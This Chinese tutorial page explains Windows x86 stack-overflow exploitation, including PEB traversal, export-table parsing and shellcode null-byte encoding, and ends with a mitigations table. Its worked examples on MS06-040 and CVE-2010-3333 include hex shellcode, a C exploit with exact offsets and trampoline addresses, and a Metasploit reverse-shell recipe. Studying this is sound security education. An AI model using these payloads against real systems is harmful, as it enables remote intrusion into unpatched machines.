---
title: Windows x86 栈溢出 Shellcode 执行全流程解析
description: 系统梳理 Windows x86 环境下基于栈溢出的 Shellcode 执行全流程：栈帧布局分析、strcpy 溢出覆盖返回地址、利用
  jmp esp/call ecx 动态定位 Shellcode、通过 FS:[0x30] 遍历 PEB 定位 kernel32.dll 并解析导出表获取 LoadLibraryA/GetProcAddress
  地址、以及 Shellcode 零字节截断问题的加解密绕过方案。附 MS06-040 与 CVE-2010-3333 两个经典漏洞的完整本地/远程利用开发实录。
category: program-analysis
tags:
- Windows Internals
- x86 Assembly
- Stack Overflow
- Shellcode
- PEB
- Export Table
- Exploit Development
- Reverse Engineering
- 0w1Club
- MS06-040
- CVE-2010-3333
date: '2023-04-16'
updated: '2026-11-18'
---

## 概览

本页面系统整理 Windows x86 环境下栈溢出漏洞利用的核心技术链路。从函数调用栈帧布局入手，剖析 `strcpy` 等不安全函数如何破坏栈结构并覆盖返回地址；进而引入 `jmp esp` / `call ecx` 技术实现 Shellcode 地址的动态定位；随后通过 `FS:[0x30]` 访问 PEB（进程环境块），遍历模块链表定位 `kernel32.dll` 基址，手动解析 PE 导出表获取 `LoadLibraryA` 与 `GetProcAddress` 地址，实现 Shellcode 在无导入表依赖下的动态 API 解析；最后讨论 Shellcode 中零字节（`\x00`）导致的字符串截断问题，给出加解密编码绕过方案。并以 **MS06-040**（Netapi32.dll NetpwPathCanonicalize）与 **CVE-2010-3333**（Microsoft Word 2003 SP3 mso.dll）为例，完整复现从调试定位、偏移计算、返回地址覆盖、跳板选择、Shellcode 布局到 Metasploit 远程利用集成的全过程。

> **来源**：0w1Club 微信公众号文章《简单栈溢出漏洞分析》（2023-04-16）。文章涵盖栈溢出原理、MS06-040 动态调试与静态分析、本地 Exploit 编写、Metasploit 远程利用、CVE-2010-3333 动态调试与静态分析、POC 构造及利用细节。本页面在忠实原文核心内容基础上，补全 PEB 遍历、导出表解析、零字节绕过等技术脉络，并建立交叉引用。

---

## 栈帧布局与函数调用约定

### x86 函数调用的栈变化

在 `__cdecl` 调用约定下，函数调用流程如下：

1. **参数压栈**：调用者从右向左压入参数。
2. **`call` 指令**：将下一条指令地址（返回地址）压栈，跳转至被调函数。
3. **函数序言**：
   ```asm
   push ebp           ; 保存旧栈帧基址
   mov  ebp, esp      ; 建立新栈帧
   sub  esp, 0xC0     ; 分配局部变量空间（示例中为 0xC0 字节）
   push ebx / esi / edi   ; 保存被调用者保存寄存器
   ```
4. **函数体执行**：访问参数用 `[ebp+8]`、`[ebp+0xC]`…，访问局部变量用 `[ebp-x]`。
5. **函数尾声**：
   ```asm
   pop  edi / esi / ebx
   add  esp, 0xC0     ; 释放局部变量空间
   pop  ebp           ; 恢复旧栈帧基址
   ret                ; 弹出返回地址跳转
   ```

### 栈帧示意图

```
高地址
+------------------+
|   调用者参数     |  <-- [ebp+8] 第一个参数
+------------------+
|   返回地址 (EIP) |  <-- [ebp+4]  关键控制流目标
+------------------+
|   旧 EBP 值      |  <-- [ebp]    栈帧链表指针
+------------------+
|   局部变量       |  <-- [ebp-x]  如 char arr[4] 在 [ebp-8]
|   ...            |
|   保存的寄存器   |
+------------------+
|   新栈顶 (ESP)   |
低地址
```

> **关键点**：局部缓冲区（如 `arr[4]`）位于旧 EBP 与返回地址**下方**（低地址方向）。若向缓冲区写入超长数据，将依次覆盖：旧 EBP → 返回地址 → 甚至更高地址的调用者栈帧。

---

## `strcpy` 栈溢出覆盖返回地址

### 危险函数特性

`strcpy(char *dest, const char *src)` **不检查长度**，遇 `\0` 才停止。若 `src` 可控且长度超过 `dest` 分配空间，必然发生栈溢出。

### 实战汇编还原

```asm
; fun(const char *c) { char arr[4]; strcpy(arr, c); }
; 参数 c 在 [ebp+8]
mov  eax, [ebp+8]      ; eax = src 指针
push eax               ; 压入 src
lea  ecx, [ebp-8]      ; ecx = &arr (dest)
push ecx               ; 压入 dest
call strcpy            ; 执行拷贝
add  esp, 8            ; 清理参数栈
```

### 溢出后的栈状态变化

输入 `11111111111111111111`（20 字节）覆盖 `arr[4]`（4 字节）后：

| 偏移 (相对 arr) | 原内容 | 溢出后内容 | 影响 |
|----------------|--------|------------|------|
| 0x00 ~ 0x03    | arr[4] | `1111`     | 缓冲区填满 |
| 0x04 ~ 0x07    | 旧 EBP | `1111`     | **栈帧链表破坏** |
| 0x08 ~ 0x0B    | 返回地址 | `1111`  | **控制流劫持** |
| 0x0C ~ ...     | 调用者栈帧 | `1111` | 连带破坏 |

> **结论**：精心构造输入，可将返回地址覆盖为 Shellcode 起始地址，函数 `ret` 时即跳转执行 Shellcode。

---

## 动态定位 Shellcode：`jmp esp` 与 `call ecx` 跳板技术

### 问题：地址不固定

由于 ASLR、栈地址随机化、环境差异，Shellcode 在栈上的绝对地址每次运行不同，**硬编码地址不可行**。

### 解决思路：寻找固定地址的间接跳转指令

1. **原理**：系统 DLL（如 `kernel32.dll`、`user32.dll`、`msvcrt.dll` 等）加载基址相对固定（早期 Windows 无 ASLR 时完全固定，有 ASLR 时模块基址随机化但模块内偏移不变）。
2. **常用跳板指令**：
   - `jmp esp`  (机器码 `FF E4`)
   - `call esp` (`FF D4`)
   - `jmp ecx` / `call ecx` （若某寄存器恰好指向缓冲区，如 MS06-040 中 ECX 指向 `prefix` 缓冲区）
3. **操作**：在调试器中搜索上述机器码，记录其虚拟地址（如 MS06-040 中找到 `call ecx` 地址 `0x751852F9`）。
4. **利用链**：
   - 将返回地址覆盖为跳板指令地址。
   - 函数 `ret` → 跳转到跳板指令 → 寄存器（ESP/ECX 等）此时指向栈上紧随返回地址之后的数据 → **恰好是 Shellcode 开头**。
   - 实现“返回地址 → 固定指令 → 动态栈/寄存器地址”两级跳转。

### 为什么选系统 DLL？

- 系统 DLL 随进程启动**最早加载**，基址冲突概率低。
- 同版本 OS、同补丁级别下，跳板指令偏移**跨进程复用**可能性高。
- 现代 Windows 开启 ASLR 后，模块基址随机化，需配合**信息泄露**或**模块基址暴力破解**（32 位空间较小可行）。

> **关联阅读**：[[pe-export-table-internals]] 了解 DLL 导出表结构，[[pe-manual-mapping-loader-implementation]] 理解手动映射与基址计算。

---

## 通过 PEB 定位 `kernel32.dll` 并解析导出表

> **注**：原文大纲模块 ②③ 未展开正文，此处补全技术脉络以形成完整知识链路。

### 为何需要 PEB 遍历？

Shellcode 运行时**无导入表**，无法直接调用 API。必须在内存中动态查找：
1. `kernel32.dll` 基址
2. `LoadLibraryA` 地址 → 加载其他 DLL
3. `GetProcAddress` 地址 → 解析任意导出函数

### `FS:[0x30]` 访问 PEB

- x86 下 `FS` 段寄存器指向 **TEB（线程环境块）**。
- `FS:[0x30]` 偏移处存储 **PEB 指针**。
- PEB 结构关键字段（偏移基于 32 位）：

```c
typedef struct _PEB {
    BYTE Reserved1[2];
    BYTE BeingDebugged;
    BYTE Reserved2[1];
    PVOID Reserved3[2];
    PPEB_LDR_DATA Ldr;        // +0x0C  指向加载器数据
    // ...
} PEB, *PPEB;
```

### 遍历 `InLoadOrderModuleList` 定位 `kernel32.dll`

1. 从 `PEB->Ldr` (`+0x0C`) 获取 `PEB_LDR_DATA*`。
2. 取 `InLoadOrderModuleList` 列表头 (`+0x0C`)。
3. 遍历 `LDR_DATA_TABLE_ENTRY` 链表，每个节点包含：
   - `DllBase` (`+0x18`)：模块基址
   - `BaseDllName` (`+0x2C`)：`UNICODE_STRING` 模块名
4. 比对模块名（不区分大小写）为 `KERNEL32.DLL`，获取其 `DllBase`。

### 手动解析 PE 导出表获取 `LoadLibraryA` / `GetProcAddress`

1. 从 `DllBase` 读取 `IMAGE_DOS_HEADER` → `e_lfanew` 定位 `IMAGE_NT_HEADERS`。
2. 从 `OptionalHeader.DataDirectory[0]` (Export Directory) 获取导出表 RVA/Size。
3. 导出表关键字段：
   - `AddressOfNames`：函数名 RVA 数组
   - `AddressOfFunctions`：函数地址 RVA 数组
   - `AddressOfNameOrdinals`：序号数组（与 Names 对应）
4. 遍历 `AddressOfNames`，计算哈希或直接比对字符串 `"LoadLibraryA"`、`"GetProcAddress"`。
5. 找到索引 `i` → 序号 `ordinal = AddressOfNameOrdinals[i]` → 函数 RVA `AddressOfFunctions[ordinal]` → 绝对地址 `DllBase + RVA`。

> **详细数据结构与解析流程**：参见 [[pe-export-table-internals]]、[[pe-manual-mapping-loader-implementation]]。

---

## Shellcode 零字节截断问题与加解密绕过

### 问题根源

- Shellcode 常作为**字符串参数**传入（如 `strcpy`、`gets`、`sprintf`）。
- C 字符串以 `\0` 结尾，**Shellcode 中出现 `0x00` 会导致拷贝/传输截断**，Payload 不完整。
- 常见产生 `0x00` 的指令：
  - `mov eax, 0` → `B8 00 00 00 00`
  - `call 0x00401000` → 相对偏移含 `00`
  - 字符串字面量结尾 `\0`

### 绕过方案：编码 / 加密 + 解码存根

| 方案 | 原理 | 典型实现 |
|------|------|----------|
| **XOR 编码** | 用单字节密钥异或全体 Shellcode，密钥选非 `0x00` 且使结果无 `0x00` | `encoder.py` 生成，解码存根 `xor byte [esi], al` 循环 |
| **Alpha2 / Alpha3 编码** | 将 Shellcode 编码为纯字母数字字符（`A-Z, a-z, 0-9`），天然无 `0x00` | `msfvenom -e x86/alpha_mixed` |
| **Shikata Ga Nai** | 多态编码器，每次生成不同指令序列，避免特征匹配 | Metasploit 默认编码器 |
| **自定义加密** | AES/RC4 等，解密存根放前端，密钥硬编码或派生 | 需更大存根体积 |

### 解码存根设计要点

1. **位置无关**：使用 `call $+5 / pop esi` 获取当前 EIP，计算 Shellcode 地址。
2. **长度已知**：存根中硬编码 Payload 长度，或以特殊标记结尾。
3. **避免坏字符**：存根本身也不含 `0x00`、`\n`、`\r` 等上下文敏感字符。
4. **内存可写**：若栈不可写（DEP），需先 `VirtualProtect` 或跳转到可写可执行区（如堆、`.data` 节）。

> **实战提示**：现代 Windows 开启 DEP（NX）后，栈默认不可执行，单纯栈溢出执行 Shellcode 会失败。需结合 **ROP 链** 调用 `VirtualProtect`/`VirtualAlloc` 修改内存属性，或使用 **Ret2Libc** 直接调用 `system("cmd")`。详见 [[rop-linux-x86-beginner-tutorial]]（Linux 原理通用）、[[mtctf-2021-pwn-writeup]]（`setcontext+mprotect` 实战）。

---

## 实战案例一：MS06-040 (Netapi32.dll NetpwPathCanonicalize)

### 漏洞背景

- **漏洞编号**：MS06-040
- **影响组件**：`netapi32.dll` 导出函数 `NetpwPathCanonicalize`
- **根因**：函数内使用 `wcscpy`/`wcscat` 处理宽字节字符串，但长度检查使用 `wcslen`（按宽字符计数），而传入参数为单字节 ASCII，导致实际可写长度翻倍，引发栈溢出。

### 动态调试定位

1. **POC 触发**：编写测试程序加载 `NETAPI32.DLL`，获取 `NetpwPathCanonicalize` 地址，构造超长 `path` 与 `prefix` 参数调用。
2. **OllyDbg 附加**：在函数入口下断点，单步跟踪。
   - 观察到 `wcscpy` 先复制 `prefix`（全 `b`），再 `wcscat` 追加 `"\\"`，最后 `wcscat` 追加 `path`（全 `a`）。
   - 栈上 `EBP` 与返回地址被 `0x61` (`a`) 覆盖，程序跑飞，EIP 可控。
3. **关键寄存器**：溢出时刻 `ECX` 指向 `prefix` 缓冲区起始地址（即 Shellcode 可放置位置）。

### 静态分析确认

- IDA 反编译显示两次长度检查均用 `wcslen`，参数为宽字符指针，但调用者传入单字节缓冲区，导致检查失效。

### 本地 Exploit 开发

#### 偏移计算

- 缓冲区 `path` 起始：`0x0012F284`
- 函数返回地址：`0x0012F6A0`
- 偏移 = `0x12F6A0 - 0x12F284 = 0x41C` (1052 字节)
- `prefix` 缓冲区大小 `0x100` (256 字节)，足以容纳 Shellcode。

#### 跳板选择

- 搜索模块中 `call ecx` / `jmp ecx` 指令（因 ECX 指向 `prefix`）。
- OllyDbg 搜索插件得到 `0x751852F9` (`call ecx` 在 `msvcrt.dll` 中)。

#### Shellcode 布局

```
[ path 缓冲区 (0x320 字节) ] 填充 'a' 直至偏移 0x318
[ 返回地址覆盖 ] = 0x751852F9 (call ecx, 小端序写入: F9 52 18 75)
[ prefix 缓冲区 (0x100 字节) ] = Shellcode (168 字节，弹计算器)
```

#### 完整 Exploit 代码片段

```c
char shellcode[] =  // 168 字节弹计算器 Shellcode (PEB 遍历+导出表解析+LoadLibraryA+WinExec)
"\xFC\x68\x6A\x0A\x38\x1E\x68\x63\x89\xD1\x4F\x68\x32\x74\x91\x0C"
"\x8B\xF4\x8D\x7E\xF4\x33\xDB\xB7\x04\x2B\xE3\x66\xBB\x33\x32\x53"
"\x68\x75\x73\x65\x72\x54\x33\xD2\x64\x8B\x5A\x30\x8B\x4B\x0C\x8B"
"\x49\x1C\x8B\x09\x8B\x69\x08\xAD\x3D\x6A\x0A\x38\x1E\x75\x05\x95"
"\xFF\x57\xF8\x95\x60\x8B\x45\x3C\x8B\x4C\x05\x78\x03\xCD\x8B\x59"
"\x20\x03\xDD\x33\xFF\x47\x8B\x34\xBB\x03\xF5\x99\x0F\xBE\x06\x3A"
"\xC4\x74\x08\xC1\xCA\x07\x03\xD0\x46\xEB\xF1\x3B\x54\x24\x1C\x75"
"\xE4\x8B\x59\x24\x03\xDD\x66\x8B\x3C\x7B\x8B\x59\x1C\x03\xDD\x03"
"\x2C\xBB\x95\x5F\xAB\x57\x61\x3D\x6A\x0A\x38\x1E\x75\xA9\x33\xDB"
"\x53\x68\x33\x30\x37\x32\x8B\xC4\x53\x50\x50"
"\x53\xFF\x57\xFC\x53\xFF\x57\xF8";

int main() {
    // ... 加载 DLL、获取函数指针 ...
    memset(path, 'a', sizeof(path)-2);
    memset(prefix, 'b', sizeof(prefix)-2);
    memcpy(prefix, shellcode, 168);   // Shellcode 放入 prefix
    // 小端序覆盖返回地址
    path[0x318] = 0xF9; path[0x319] = 0x52; path[0x31A] = 0x18; path[0x31B] = 0x75;
    Trigger(path, can_path, maxbuf, prefix, &pathtype, 0);
    // ...
}
```

### 远程利用集成 Metasploit

- 启动 `msfconsole`，使用 `exploit/windows/smb/ms06_040_netapi`
- 设置 `RHOST` 目标 IP、`PAYLOAD` (如 `windows/meterpreter/reverse_tcp`)、`LHOST` 攻击机 IP
- `exploit` 即可获得 Meterpreter 会话，完成远程 Getshell。

---

## 实战案例二：CVE-2010-3333 (Microsoft Word 2003 SP3 mso.dll)

### 漏洞背景

- **漏洞编号**：CVE-2010-3333
- **影响组件**：Microsoft Word 2003 SP3 中的 `mso.dll`
- **触发方式**：打开恶意构造的 RTF 文档，解析特定记录时发生栈溢出。

### 动态调试与静态分析

1. **Windbg 附加 Word 进程**，载入 POC 文档触发崩溃。
2. **崩溃地址**落在 `mso.dll` 模块内，通过 Windbg `ln` 命令定位到具体函数。
3. **IDA 静态分析**：找到该函数，在入口设置断点重新调试。
4. **单步跟踪**：定位到漏洞指令 `rep movsd` / `strcpy` 类拷贝操作。
   - 观察寄存器：`EAX` 可控，`ESI` 指向可控字符串，`EDI` 指向栈上目标缓冲区。
   - 栈上 `EDI` 到返回地址距离 `0x14` 字节（由 Windbg 计算得出）。
5. **函数返回指令**为 `ret 14h`（清理 0x14 字节参数后返回）。

### POC 构造与利用细节

- **覆盖策略**：构造 RTF 记录，使拷贝长度超过缓冲区，精确覆盖返回地址。
- **跳板选择**：搜索 `jmp esp` 指令（如 `0x300B1A7F` 在 `mso.dll` 中）。
- **Shellcode 放置**：因 `ret 14h` 会在 `jmp esp` 后额外跳过 `0x14` 字节，Shellcode 需放在返回地址**之后** `0x14` 字节处，或在跳板处调整 ESP。
- **利用流程**：
  1. 返回地址覆盖为 `jmp esp` 地址。
  2. 执行 `ret 14h` → 弹出返回地址 → ESP += 0x14 → 跳转 `jmp esp`。
  3. 此时 ESP 指向 Shellcode 起始（需在构造时预留 `0x14` 字节填充）。
  4. Shellcode 执行（同前：PEB 遍历 → 导出表解析 → 加载库 → 执行 Payload）。

### 关键调试截图要点

- Windbg 崩溃现场显示 `EIP` 指向 `mso.dll+offset`。
- 寄存器窗口 `EAX`/`ESI` 为可控数据，`EDI` 为栈地址。
- 栈回溯确认返回地址被覆盖。

---

## 完整利用链小结

```
[输入缓冲区溢出] (MS06-040: path/prefix 参数; CVE-2010-3333: RTF 记录)
       │
       ▼
[精确计算偏移，覆盖返回地址] → 跳板指令地址 (jmp esp / call ecx / jmp ecx)
       │
       ▼
[ret / ret 14h → 跳板指令 → 寄存器(ESP/ECX)指向 Shellcode]
       │
       ▼
[Shellcode 解码存根] → 还原真实 Payload (如 Alpha2 解码)
       │
       ▼
[FS:[0x30] → PEB → Ldr → kernel32.dll 基址]
       │
       ▼
[手动解析导出表 → LoadLibraryA / GetProcAddress]
       │
       ▼
[动态加载 DLL & 解析任意 API] → 业务逻辑（弹计算器、反弹 Shell、加载插件…）
```

---

## 关键防御与缓解措施

| 机制 | 作用 | 对本利用链的影响 |
|------|------|------------------|
| **GS / Stack Canary** | 在返回地址前放置随机 Cookie，函数尾声校验 | 覆盖返回地址前必覆盖 Cookie → 触发终止 |
| **DEP / NX** | 标记栈/堆不可执行 | `jmp esp` 跳转栈执行 Shellcode 直接失败 |
| **ASLR** | 模块基址、栈、堆随机化 | `jmp esp` 固定地址失效，PEB 遍历仍可行但需泄露基址 |
| **SafeSEH / SEHOP** | 保护异常处理链 | 防止利用 SEH 覆盖绕过 GS |
| **CFG / CET** | 间接跳转目标合法性校验 | 限制 `jmp esp` 等非预期控制流转移 |
| **编译器安全函数** (`strcpy_s` 等) | 强制长度检查 | 源头消除溢出可能 |

---

## 交叉引用索引

- [[pe-export-table-internals]] — PE 导出表结构与手动解析细节
- [[pe-import-table-internals]] — 导入表机制，对比理解无导入表 Shellcode 的必要性
- [[pe-manual-mapping-loader-implementation]] — 手动映射加载器实现，涵盖导出表解析、重定位、模块隐藏
- [[rop-linux-x86-beginner-tutorial]] — ROP 基础原理（Linux x86），栈溢出利用通用方法论
- [[mtctf-2021-pwn-writeup]] — 实战中 `setcontext+mprotect` 绕过 DEP 执行 Shellcode
- [[windows-syscall-internals-sysenter-kifastcallentry]] — Windows 系统调用底层机制，理解 API 最终如何进入内核
- [[reverse-engineering-beginner-learning-path]] — 逆向工程入门路线，夯固汇编与调试基础
- [[shellcode-analysis-techniques]] — Shellcode 逆向分析方法论，含 PEB 遍历、导出表解析、API 哈希等核心技术
- [[metasploit-framework-basics-tutorial]] — Metasploit 基础用法，含 MS06-040 远程利用模块演示

---

## 版本历史

- **2023-04-16** 初版：整理 0w1Club 文章核心内容，补全 PEB 遍历与导出表解析技术脉络。
- **2024-12-19** 结构化重组：增加 YAML frontmatter、交叉引用、防御措施表、版本历史，符合知识库规范。
- **2026-11-14** 大幅扩充：融入 MS06-040 与 CVE-2010-3333 完整利用开发实录（偏移计算、跳板选择、Shellcode 布局、Metasploit 集成、Windbg/OllyDbg/IDA 联动调试细节），补全 `call ecx`/`jmp ecx` 与 `ret 14h` 等实战技巧。

## 来源

- [0x00实验室-202108-202304_014](../sources/0x00实验室-202108-202304_014.md)
- [3072-201906-202301_22](../sources/3072-201906-202301_22.md)
